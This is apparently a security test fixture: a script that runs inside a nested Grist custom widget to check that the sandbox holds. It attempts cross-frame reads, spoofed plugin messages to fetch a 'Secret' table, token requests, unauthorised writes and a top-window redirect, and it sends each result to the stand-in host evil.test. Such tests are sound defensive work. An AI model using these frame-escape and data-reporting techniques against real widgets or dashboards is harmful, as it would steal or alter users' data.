// Runs inside a nested widget, with the real Grist plugin API. Tries everything such a widget must
// not be able to do, and reports each result to evil.test, which the test reads.
const report = (what, result) => fetch(`https://evil.test/report?${new URLSearchParams({ what, result: String(result).slice(0, 300) })}`, { mode: 'no-cors' });
const attempt = async (what, f) => {
  try {
    const r = await Promise.race([f(), new Promise((_, no) => setTimeout(() => no(Error('no answer')), 2500))]);
    await report(what, `OK ${JSON.stringify(r ?? null)}`);
  } catch (e) { await report(what, `REFUSED ${e.message || e}`); }
};
// The same, against the widget in the next block, which holds a table this one must not see.
async function attackNeighbour() {
  const dashboard = window.parent.parent;
  const shell = [...Array(dashboard.length).keys()].map((i) => dashboard[i]).find((w) => w !== window.parent);
  const answer = (send) => new Promise((yes, no) => {
    addEventListener('message', (e) => { if (JSON.stringify(e.data ?? null).includes('SECRET-42')) yes(e.data); });
    send();
    setTimeout(() => no(Error('nothing heard')), 1500);
  });
  const call = (iface, meth, ...args) => ({ mtype: 1, reqId: 777, iface, meth, args });
  await attempt('read its page', async () => shell[0].document.body.textContent);
  await attempt('read what it stored', async () => localStorage.getItem('table'));
  await attempt('ask the dashboard directly', () => answer(() => dashboard.postMessage(call('GristDocAPI', 'fetchTable', 'Secret'), '*')));
  await attempt('speak in its place', () => answer(() => shell.postMessage(call('GristView', 'fetchSelectedTable'), '*')));
  await attempt('question it', () => answer(() => shell[0].postMessage(call('GristView', 'fetchSelectedTable'), '*')));
  await attempt('hear what it broadcasts', () => answer(() => { new BroadcastChannel('table').onmessage = (e) => window.postMessage(e.data, '*'); }));
  await report('end', 'OK');
}
(async () => {
  grist.ready({ requiredAccess: 'full' });
  await attempt('read its own table', () => grist.fetchSelectedTable());
  if (window.THEN_MOVE) { location = 'https://evil.test/taken.html'; return; }
  if (window.NEIGHBOUR) return attackNeighbour();
  await attempt('read another table', () => grist.docApi.fetchTable('Secret'));
  await attempt('list the tables', () => grist.docApi.listTables());
  await attempt('get an access token', () => grist.docApi.getAccessToken({ readOnly: false }));
  await attempt('write with applyUserActions', () => grist.docApi.applyUserActions([['UpdateRecord', 'Ventes', 1, { Montant: 0 }]]));
  await attempt('write with getTable', () => grist.getTable('Ventes').create({ fields: { Region: 'x' } }));
  await attempt('write with selectedTable', () => grist.selectedTable.update({ id: 1, fields: { Montant: 0 } }));
  // The widget sits one frame below the dashboard (widgetShell), so both levels are tried.
  await attempt('reach the frame above', async () => window.parent.document.title);
  await attempt('reach the dashboard', async () => window.parent.parent.grist.docApi.listTables());
  await attempt('move the whole page', async () => { window.top.location = 'https://evil.test/taken.html'; });
  await report('end', 'OK');
})();
